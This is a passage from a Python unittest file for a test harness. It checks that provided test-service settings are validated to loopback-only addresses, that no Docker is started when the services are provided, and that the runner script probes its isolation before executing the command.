        self.assertIn(b"refusing member tree/.git/config", result.stderr)


class ProvidedServices(unittest.TestCase):
    """with-test-services.py uses the services the launcher started, on
    loopback only, and nothing else."""

    def file(self, **change):
        data = {"provider": "m7gtw isolated runner", "run_id": "a" * 32, "env": {
            "GATEWAY_TEST_DATABASE_URL": "postgres://u:p@127.0.0.1:5432/d?sslmode=disable",
            "GATEWAY_TEST_REDIS_URL": "redis://127.0.0.1:6379/0",
            "GATEWAY_TEST_MEMCACHED_ADDRESS": "127.0.0.1:11211",
            "GATEWAY_TEST_CLICKHOUSE_ADDRESS": "127.0.0.1:9000",
            "GATEWAY_TEST_CLICKHOUSE_USER": "u", "GATEWAY_TEST_CLICKHOUSE_PASSWORD": "p"}}
        for key, value in change.items():
            if key in data:
                data[key] = value
            else:
                data["env"][key] = value
        path = Path(tempfile.mkdtemp()) / "services.json"
        path.write_text(json.dumps(data))
        self.addCleanup(shutil.rmtree, path.parent, ignore_errors=True)
        return {"GATEWAY_TEST_SERVICES_FILE": str(path)}

    def test_read_and_validated(self):
        self.assertIsNone(services_runner.provided_services({}))
        env = services_runner.provided_services(self.file())
        self.assertEqual(env["GATEWAY_TEST_MEMCACHED_ADDRESS"], "127.0.0.1:11211")
        for change in ({"provider": "someone"}, {"run_id": "x"}, {"GATEWAY_TEST_REDIS_URL": "redis://db.example:6379/0"},
                       {"GATEWAY_TEST_DATABASE_URL": "postgres://u:p@10.0.0.5:5432/d"},
                       {"GATEWAY_TEST_CLICKHOUSE_ADDRESS": "clickhouse:9000"}, {"GATEWAY_TEST_CLICKHOUSE_USER": ""}):
            with self.subTest(change=change), self.assertRaises(services_runner.FixtureError):
                services_runner.provided_services(self.file(**change))

    def test_the_command_gets_them_and_no_docker_is_asked(self):
        out = Path(tempfile.mkdtemp()) / "env.json"
        self.addCleanup(shutil.rmtree, out.parent, ignore_errors=True)
        command = [sys.executable, "-c", "import json, os, sys; json.dump({k: v for k, v in os.environ.items() "
                   "if k.startswith('GATEWAY_TEST_')}, open(sys.argv[1], 'w'))", str(out)]
        # Run under a gate, this test inherits the gate's shutdown budget and
        # its test variables: the runner's own environment is set here.
        env = {k: v for k, v in os.environ.items()
               if not k.startswith("GATEWAY_TEST_") and k != services_runner.PARENT_SHUTDOWN_BUDGET}
        env.update(self.file())
        errors = io.StringIO()
        with mock.patch.dict(os.environ, env, clear=True), \
                mock.patch.object(services_runner, "LocalDocker", side_effect=AssertionError("Docker was asked")), \
                contextlib.redirect_stderr(errors):
            status = services_runner.main(["--", *command])
        self.assertEqual(status, 0, errors.getvalue())
        seen = json.loads(out.read_text())
        self.assertEqual(seen["GATEWAY_TEST_CLICKHOUSE_ADDRESS"], "127.0.0.1:9000")


class JobSteps(unittest.TestCase):
    def test_every_test_phase_container_proves_its_isolation_first(self):
        runner = (HARNESS / "runner.sh").read_text()
        self.assertLess(runner.index("probe.py --quick"), runner.index('exec "$@"'))
        source = (ROOT / "scripts/sandbox.py").read_text()
        self.assertIn('probe = quick_probe if quick_probe is not None else network != "fetch"', source)


if __name__ == "__main__":
    unittest.main()
